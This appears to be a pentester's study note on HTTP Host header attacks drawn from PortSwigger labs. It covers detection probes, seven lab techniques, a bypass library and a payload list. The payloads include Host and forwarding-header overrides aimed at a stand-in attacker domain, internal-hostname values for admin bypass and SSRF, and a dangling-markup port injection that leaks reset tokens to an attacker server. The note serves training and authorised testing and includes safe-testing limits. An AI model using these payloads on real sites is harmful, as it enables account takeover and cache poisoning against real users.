# HTTP Host Header Attacks

## Sources
- Password reset poisoning: https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning
- Lab: Password reset poisoning via dangling markup: https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup
- PortSwigger Research, Browser-Powered Desync Attacks (connection-state / first-request routing sections): https://portswigger.net/research/browser-powered-desync-attacks
- Read 2026-11-14. Lab count verified: 7 labs (2 Apprentice, 4 Practitioner, 1 Expert).

## When and where to test
- Any flow where the app builds absolute URLs from the request: password-reset emails, email verification links, invoices/receipts, redirects, canonical links, sitemap/robots generation.
- Virtual-hosted apps, reverse-proxy front ends, and apps behind CDNs/load balancers: Host controls routing, cache keys, and which back end serves the request.
- Test whenever an email or link echoes a domain you can influence, and whenever internal/admin behavior differs by hostname.

## Detection probes
1. Baseline: request a password reset (own account) with the normal Host; record the link host in the received email.
2. Override probes, one at a time, same reset flow: `Host: evil.example`, `X-Forwarded-Host: evil.example`, `X-Host: evil.example`, `X-Forwarded-Server: evil.example`, `X-Forwarded-Port`, absolute-form request line (`GET https://evil.example/...`). Record which (if any) changes the emailed link host.
3. Duplicate/conflicting Host headers and Host with port (`target:arbitraryport`, non-numeric port) to find validation gaps.
4. Virtual-host probing: `Host: localhost`, `Host: internal`, `Host: 127.0.0.1`, and the app's internal hostnames (from errors/docs) on admin paths; watch for changed behavior (admin UI, debug output, different app).
5. Cache/route probes: same request with different Host values; compare status, body, and cache headers for routing or caching differentials.

## Test cases
1. **Basic password reset poisoning (Apprentice).** Submit a reset for your own account with `Host` pointing at your own domain. If the emailed reset link uses your host, the app builds reset URLs from Host. Full chain (lab): victim clicks → token lands on attacker's server → attacker replays token on the real site.
2. **Host header authentication bypass (Apprentice).** The app treats requests to an internal hostname as trusted (e.g. localhost-only admin). Sending the internal hostname in Host bypasses authentication on admin functionality. Technique: enumerate candidate internal hostnames and test admin paths with each.
3. **Web cache poisoning via ambiguous requests (Practitioner).** Front end and cache disagree about which host header wins (e.g. `Host` vs `X-Forwarded-Host`), so a poisoned response keyed to one host is served to others. Technique: find host-header pairs that produce different back-end responses under the same cache key.
4. **Routing-based SSRF (Practitioner).** Host controls which back end the proxy routes to; a crafted Host routes the request to an internal service, and its response is returned. Technique: test Host values naming internal services/hostnames.
5. **SSRF via flawed request parsing (Practitioner).** Parser differentials (absolute-form URLs, embedded credentials, port tricks) make the front end and back end disagree about the target host, steering requests server-side. Technique: absolute URLs and malformed Host forms.
6. **Host validation bypass via connection state attack (Practitioner).** First-request routing: the front end routes by the first request's Host on a connection, then reuses that back-end connection for later requests. Send a benign first request to pin routing, then a second request on the same connection with a poisoned Host that reaches the back end unchecked. Technique: connection reuse + Host switch mid-connection.
7. **Password reset poisoning via dangling markup (Expert).** Host domain is validated, but an arbitrary non-numeric port is accepted. The port field breaks out of a string in the email HTML (sanitized by DOMPurify, but dangling markup survives) and exfiltrates the new password/token to the attacker's server when the email HTML is rendered/fetched. Technique: `Host: target:'<a href="//own-server/` style port injection; observe exfiltration in your own server logs.

## Bypass library
- **Forwarding headers:** `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`, `Forwarded: host=...` — tried when direct Host is validated; middleware often trusts them.
- **Port injection:** `Host: target:arbitrary` / non-numeric port accepted while the domain is checked; quote-breakout via the port field.
- **Duplicate Host:** two Host headers; front end uses one, back end the other.
- **Absolute-form request line:** `GET https://evil.example/path HTTP/1.1` with a normal Host; some parsers take the URL host.
- **Case/whitespace:** `HoSt:`, trailing dot (`target.`), trailing whitespace, default-port forms.
- **Connection-state:** first-request routing pin + Host switch on a reused connection.

## Payloads
- `Host: evil.example` / `X-Forwarded-Host: evil.example` / `X-Host: evil.example` / `X-Forwarded-Server: evil.example`
- `Host: target:1337`, `Host: target:arbitraryport`, `Host: target:'<a href="//evil.example/`
- `Host: localhost`, `Host: 127.0.0.1`, `Host: internal`, `Host: target.` (trailing dot)
- Absolute form: `GET https://evil.example/forgot-password HTTP/1.1` + `Host: target`
- Duplicate: two `Host` headers with different values in one request.

## Impact notes
- Password reset poisoning: full account takeover of any user who clicks (or whose mail scanner fetches) the poisoned link.
- Auth bypass / routing SSRF: admin access or internal-service reachability from an unauthenticated request.
- Cache poisoning via host ambiguity: poisoned responses served to other users.

## Safe-testing notes
- Own account + own domain only. Prove link-host control via your own reset email; never submit resets for real users with a poisoned host, never collect real users' tokens.
- Stop at the email: if your own reset link's host changes, that is the finding. Do not replay tokens for other accounts.
- Host/route probing is low-volume by nature; keep it that way.

## Coverage
- Labs enumerated: 7/7. Pages read: password-reset-poisoning explainer (full), dangling-markup lab page (search excerpts), connection-state research (search excerpts). The main host-header topic overview and the routing/SSRF lab pages were not fully fetched (one 429 upstream, not retried); those entries describe techniques at the level the fetched material supports. No content invented.
